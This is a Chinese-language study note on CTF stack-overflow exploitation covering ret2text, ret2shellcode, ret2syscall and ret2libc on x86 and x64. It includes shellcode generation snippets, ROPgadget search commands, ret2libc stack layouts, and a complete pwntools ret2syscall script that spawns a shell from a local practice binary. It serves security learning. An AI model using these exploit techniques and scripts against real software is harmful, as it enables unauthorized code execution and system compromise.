ret2libc&ret2syscall---X86&X64

## 2. CTF模板，套路

### X86 -cdecl

x86函数调用，压栈顺序是：返回地址，old_ebp, 最后一个函数参数,,,,,第一个函数参数，局部变量； 结果通过ax寄存器返回。

x86系统调用：ax保存系统调用号，bx,cx,dx、si、di依次保存第一二三个参数。



#### 基本ret劫持

##### ret2text   --代码段中有现成的shellcode可以用

##### ret2shellcode    ---存在即可写又可执行的段内存。

```
asm(shellcraft.i386.linux.sh(), arch="i386")
或者
context(os='linux',arch='i386')
shellcode = asm(shellcraft.sh())
```



#### ROP

2. 

   

##### ret2int80

- 正常调用汇编代码，以及调用栈与寄存器布局

  ![1655529744029](C:\Users\l00579393\AppData\Roaming\Typora\typora-user-images\1655529744029.png)

- exp栈布局

  ```
  - a set of addr of  "add eax /mov eax 等eax操作指令; ret " 的gadget, 以构造目标系统调用号
  或者 - addr of pop eax;ret;
  	- value of syscall num
  
  - addr of other gadgets of make ebx, ecx, edx,esi,edi， if needed;
  
  - addr of  int 80 gadget
  ```

- POC脚本

  - ROP工具写POC

    ```
    ## 目标是系统调用函数 execve("/bin/sh",NULL,NULL)
    ## 参数构造
    ```

  系统调用号，即 eax 应该为 0xb

    ROPgadget --binary ./rop.bin  --only 'pop|ret' | grep 'eax'
  #假设查到结果如下0x080bb196 : pop eax ; ret
    	则payload如下；
  	p32(0x080bb196)
    	p32(0xb)

  第一个参数，即 ebx 应该指向 /bin/sh 的地址，其实执行 sh 的地址也可以。

    ROPgadget --binary ./rop.bin --string '/bin/sh' 

  第二个参数，即 ecx 应该为 0

  第三个参数，即 edx 应该为 0

    ROPgadget --binary ./rop.bin  --only 'pop|ret' | grep 'ecx|edx'

  触发系统调用

    ROPgadget --binary ./rop.bin  --only 'int'

  ```
    备注：1、需要记住函数原型 ，通过vscode配置lib头文件可以做到
  
    ​			2、需要记住系统调用号。  直接查看linux系统自带的lib库头文件就行。/usr/include/asm/unistd.h （64位下是unistd_64.h）
  
  - pwntools自动化脚本
  
  使用pwntool的ROP模块，可以不用记录系统调用的调用号，记得函数名字就行。
  ```

##### ret2libc

1. ret2plt   --shellcode虽然在公共库，但是通过plt让其等价于ret2text,但是只能到达函数代码的入口处。也就是只能触发lib库函数的调用，但是函数参数要自己构造

- 正常调用函数栈与寄存器以及相关汇编代码参考

- exp栈布局

  ```
  - addr of system
  - addr of next lr after system                 --------模拟的是system函数调用的时候的函数栈上的LR，
  - addr of .rodata of "/bin/sh"                   --------模拟的是system函数调用的时候的函数栈上的para,先压栈para,然后lr,然后就到了SP指向的位置。所以此处为sp+4
  ```

    

- POC脚本

  - libcsearch + IDA + pwntools

  - 完全pwntools脚本

    ```python
    lr_to_overlay = p32(e.plt["system"])
    system_lr = b'0' * 4  # 直接get shell,不打算返回，所以不重要
    system_para1_cmd = p32(next(e.search(b"/bin/sh")))
    payload = padding_before_lr + lr_to_overlay + system_lr + system_para1_cmd
    ```

2. 执行不在plt，但是在libc.so共享库中的函数。  

   1）因为系统默认alsr, libc默认pie, 所以libc中函数位置不固定

   2）可执行程序得是动态链接才会加载lib.so。否则静态链接，只会编译需要用到的libc函数。

   方法一： 利用ret2plt修改got表，让执行其他函数的时候，实际跳到目标libc函数

   方法二： 利用ret2plt泄露got表内容，里面记录libc中函数的实际加载地址。利用libc二进制代码段中各函数代码实际偏移，计算得出其他libc函数地址。 可以使用libcsearch工具，或者pwntools elf, 或者pwntools dynelf.

#### 中高级ROP

JOP

ret2csu

ret2reg



### X64  -system v abi

函数调用规则：依次使用如下寄存器传递参数rdi、rsi、rdx、rcx、r8、r9(1-6个参数。当参数为 7 个以上时， 前 6 个与前面一样， 但后面的依次从 "右向左" 放入栈中。

系统调用：ax保存系统调用号，rdi、rsi、rdx、rcx、r8、r9传递参数。和函数调用一样，和x86正好相反。

##### ret2text

如何控制跳转执行二进制中已有的代码，尤其是执行plt["write"]函数，是后续ret2libc泄露运行地址的关键手段。

##### ret2shellcode      

--如果没有线程可以利用的shellcode，就得自己写入目标内存中。

```
asm(shellcraft.amd64.linux.sh())
或者
context(os='amd64',arch='amd64')
shellcode = asm(shellcraft.sh())
```



##### ret2syscall

- 正常调用汇编代码

- 栈/寄存器布局

  思路：
  1、想办法调用execve("/bin/sh",null,null)
  2、借助栈来传入字符串/bin/sh
  3、系统调用execve

  ```
  rax = 0x3b(64bit)
  rdi = bin_sh_addr
  rsi = 0
  rdx = 0
  ```

  

- POC

先查找代码片段地址：

```
ROPgadget --binary ret2syscall --only "pop|ret" | grep "rax"
ROPgadget --binary ret2syscall --only "syscall|ret"

```

```
from pwn import *
context.arch = 'amd64'
offset = 24
p = process('./ret2syscall')
bin_sh_addr = 0x4a12e4
rax_rdx_rbx_addr = 0x4787c6
rdi_addr = 0x4014e6
rsi_addr = 0x401607
syscall_addr = 0x4673f5
payload = flat('a'*offset,rdi_addr,bin_sh_addr,rax_rdx_rbx_addr,59,0,0,rsi_addr,0,syscall_addr)
p.sendline(payload)
p.interactive()

```

- 自动化

```
ROPgadget --binary inndy_rop --ropchain
或者
ropper --file inndy_rop --chain execveropper --file inndy_rop --chain execve

```



##### ret2libc

ret2syscall的前提是主体进程中包含syscall的符号才行。这只在静态编译连接了lib库的场景才可以。大部分情况下都是动态链接的libc中才有syscall。但是主题进程的plt中对于write,read这种库函数的使用则是几乎无可避免的，因此使用ret2libc效果更好。

再就是如果利用plt中libc函数如果可以泄露libc的基地址，则可以使用大量的libc中的其他函数和gadget.

- 栈布局

  ```
  - ret
  - pop rdi; ret
  - addr of ro.data "/bin/sh"
  - addr of system
  
  ```

  

```

```

​    

## 一些坑和经验总结

- 如何决定采用哪种技术

- arr[index++] = a 代码在汇编层面实际是：

  temp = index;

  ++index;

  arr[temp] = a;

- 关于栈的16字节对齐。

  - call指令压入8字节返回地址， callee函数prologue压入ebp.  正好16个字节，此时bp和sp都是16字节对齐的。后续局部变量内存预留，包括形参内存预留，汇编器也会保证其16字节对齐。可以看到申请的大小基本都是X0个。
  - epilogue中leave + ret又弹出bp和ip，正好16个字节给后续代码用。
  - 但是如果我们ret的是地址是一个函数的代码开头prologue。则push bp会导致不是16字节对齐，在执行浮点运算等一些场景会出错。 即call + prologue没有问题，但是leave/pop + ret+prologue会导致不对齐(+16-8)。需要改成ret,+ pop, ret, + prologue.

- exp往LR处移动的时候，一定要注意，不要把其他移动过程中会遇到的局部变量给覆盖了错误的值。导致EXP无法滑倒到ret处。

- 字符编码问题

- x86环境传入[字符串](https://so.csdn.net/so/search?q=字符串&spm=1001.2101.3001.7020)/bin///sh  。主要是因为四个字节只能传递/bin,然后传递/sh的收却一个字节会补充零。

- aslr是系统默认开启的，其能否发挥作用取决于具体程序（可执行文件或共享库）有没有在编译过程中使用了pie 或pic

  在正常pwn的过程中，如果可执行程序动态链接并且自身未开启pie，则可以使用可执行程序中的指令的地址覆盖返回地址，但是能否使用共享库中的指令地址作为返回地址，取决于该共享库是否开启了pic

  （2）系统ASLR 2，关闭pie
  共享库、栈、mmap() 、VDSO、堆开启随机化，程序 .bss，.text，.data段地址固定

  ```
  （1）系统ASLR 2，开启pie
  共享库、栈、mmap() 、VDSO、堆、程序 .bss，.text，.data段地址全部开启随机化
  
  （2）系统ASLR 2，关闭pie
  共享库、栈、mmap() 、VDSO、堆开启随机化，程序 .bss，.text，.data段地址固定
  
  （3）系统ASLR 1，开启pie
  共享库、栈、mmap() 、VDSO、堆、程序 .bss，.text，.data段地址全部开启随机化
  
  （4）系统ASLR 1， 关闭pie
  共享库、栈、mmap() 、VDSO、开启随机化，程序 .bss，.text，.data段，堆地址固定
  
  （5）系统ASLR 0
  共享库、栈、mmap() 、VDSO、程序 .bss，.text，.data段，堆地址固定，不开启随机化
  
  ```

  ---------有一种利用技术叫做栈迁移。 他就是把栈搬到了.bss，这样的好处是栈地址固定，且初始化是0.

- 在linux 查看32位的系统调用号

  ```
  cat /usr/include/asm/unistd_32.h 
  
  ```

  查看64位的系统调用号

  ```
  cat /usr/include/asm/unistd_64.h 
  
  ```

  不同环境上的调用号是不同的。	

- 打开IDA之后，看下他的export，了解这个so对外提供了哪些符号，这些都是用户自己实现的，而且还是入口函数。一般是问题所在的地方或者问题利用入口。

## 1. 原理与环境

### 整体原理

EXP -- RET -- shellcode(payload)

### 方法提炼，各类ret,rop

### ctf原理与环境准备

### 调试

## 3. 参考

### CTF靶场

### CTF资料

### 帮助文档

​	pwntools帮助文档

​	lib头文件

[基本 ROP - CTF Wiki (ctf-wiki.org)](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/)


